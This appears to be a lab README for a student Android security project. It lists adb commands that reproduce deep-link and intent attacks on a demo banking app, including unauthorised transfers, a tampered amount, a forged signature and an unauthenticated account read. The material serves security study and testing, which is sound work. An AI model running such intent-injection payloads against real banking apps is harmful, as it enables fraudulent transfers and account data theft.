# Attack payloads and ADB reproduction

> **Host note:** HTTPS payloads below use the default `bankdemo.test` host. For builds made with `-PlinkHost=adamsoto-cyberfellow.github.io`, substitute that host. Signed links must be generated fresh with `automation/scripts/sign-link.py`; the forged-signature example is intentionally invalid.

Every payload EvilDemo fires has an exact `adb shell am start` equivalent here,
so teammates can reproduce each case **without installing EvilDemo**. These use
implicit intents (`-a android.intent.action.VIEW` with a data URI and no target
component), which is what the routing experiments require.

Canonical route contract (from BankDemo, issue #2):

- Transfer: `.../transfer?to=<acct>&amount=<dollars>&memo=<text>`
- Hardened integrity envelope: `&ts=<unixSeconds>&nonce=<random>&sig=<hex HMAC-SHA256>`
- View account: `.../account?id=<acct>`
- Custom scheme host = `bankdemo`; HTTPS host = `bankdemo.test`
- Transfers debit the victim's primary account `A-1001`; `A-2001` is the attacker destination.

Install **one** BankDemo flavor at a time alongside EvilDemo so competing
installs do not distort routing.

## Custom-scheme transfer
```bash
adb shell am start -a android.intent.action.VIEW \
  -c android.intent.category.BROWSABLE \
  -d "bankdemo://transfer?to=A-2001&amount=5000&memo=evil"
```

## HTTPS transfer
```bash
adb shell am start -a android.intent.action.VIEW \
  -c android.intent.category.BROWSABLE \
  -d "https://bankdemo.test/transfer?to=A-2001&amount=5000&memo=evil"
```

## HTTPS transfer, tampered amount
```bash
adb shell am start -a android.intent.action.VIEW \
  -c android.intent.category.BROWSABLE \
  -d "https://bankdemo.test/transfer?to=A-2001&amount=50000&memo=evil"
```

## HTTPS transfer, forged signature (attacker cannot compute a valid sig)
```bash
adb shell am start -a android.intent.action.VIEW \
  -c android.intent.category.BROWSABLE \
  -d "https://bankdemo.test/transfer?to=A-2001&amount=5000&memo=evil&ts=9999999999&nonce=forged&sig=deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef"
```

## HTTPS unauthenticated account read
```bash
adb shell am start -a android.intent.action.VIEW \
  -c android.intent.category.BROWSABLE \
  -d "https://bankdemo.test/account?id=A-1001"
```

## Legitimate, correctly SIGNED hardened transfer (positive control)
A valid hardened transfer needs a fresh `ts`, a unique `nonce`, and a correct
`sig`. Generate one with the helper (it knows the demo HMAC key):

```bash
python3 automation/scripts/sign-link.py --to A-2001 --amount 100
```

It prints both the full URL and a ready-to-run `adb shell am start` command.
Signing in first (in BankDemo) is still required: the hardened build also checks
authentication and account ownership.

## Reading the evidence
```bash
# BankDemo decisions and actions:
adb logcat -s BankDemo:V
# EvilDemo delivery / interception:
adb logcat -s EvilDemo:V
# App Links verification status:
adb shell pm get-app-links com.group6.bankdemo
```
